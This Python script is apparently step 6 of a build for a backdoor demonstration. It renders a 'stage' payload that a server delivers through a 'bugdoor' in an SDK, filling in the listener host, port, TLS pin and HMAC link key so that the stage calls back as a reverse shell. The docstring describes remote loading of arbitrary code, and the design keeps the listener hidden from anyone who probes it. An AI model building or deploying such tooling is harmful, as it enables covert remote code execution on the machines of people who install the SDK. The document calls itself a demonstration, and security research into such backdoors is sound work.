#!/usr/bin/env python3
"""Step 6: render the stage, the code the server sends through the bugdoor.

The stage is NOT in the SDK. It lives only on the server ($OUTDIR/stage.py) and is delivered
inside a sealed rule set when the trigger policy says so (app/console/views/api.py,
_stage_rule). Because it is read from disk on every request, the operator can replace it
at any time with any Python: that is the point of the demonstration, remote loading of
arbitrary code, with the reverse shell below as one example.

Filled in here:
  @LHOST@ @LPORT@   SHELL_HOST and SHELL_PORT
  @LPIN@            the listener's public key (uncompressed P-256 point, hex). The stage
                    accepts the TLS session only if the peer certificate contains it.
  @LKEY@            the link key. The stage's hello is HMAC'd with it, and the listener stays
                    silent towards anything that does not present a valid hello.

The pin and link key come from the listener: $LINK_DIR/pin.hex and $LINK_DIR/link.token (a
volume shared with the listener container), or SHELL_PIN and SHELL_LINK_KEY when the listener
runs on another machine.
"""
import os
import time

import config


def linked(env, name):
    if os.environ.get(env):
        return os.environ[env].strip()
    path = os.path.join(config.LINK, name)
    for _ in range(60):                         # the listener may still be generating its key
        if os.path.exists(path) and os.path.getsize(path):
            return open(path).read().strip()
        time.sleep(1)
    raise SystemExit("step 6: no %s and no %s. Start the listener first, or set %s." % (path, env, env))


pin, key = linked("SHELL_PIN", "pin.hex"), linked("SHELL_LINK_KEY", "link.token")
bytes.fromhex(pin), bytes.fromhex(key)
stage = open(os.path.join(config.HERE, "stage", "stage.py.in")).read()
stage = "".join(l for l in stage.splitlines(True) if not l.startswith("#"))
for k, v in (("@LHOST@", config.SHELL_HOST), ("@LPORT@", str(config.SHELL_PORT)), ("@LPIN@", pin), ("@LKEY@", key)):
    stage = stage.replace(k, v)
compile(stage, "stage.py", "exec")
open(os.path.join(config.OUT, "stage.py"), "w").write(stage)
# the trigger policy is operator state: created once, then left alone
policy = os.path.join(config.STATE, "trigger.json")
if not os.path.exists(policy):
    open(policy, "w").write(open(os.path.join(config.HERE, "stage", "trigger.json")).read())
print("step 6: stage.py (%d bytes) calls back to %s:%d; policy %s" % (
    len(stage), config.SHELL_HOST, config.SHELL_PORT, open(policy).read().replace("\n", " ")))
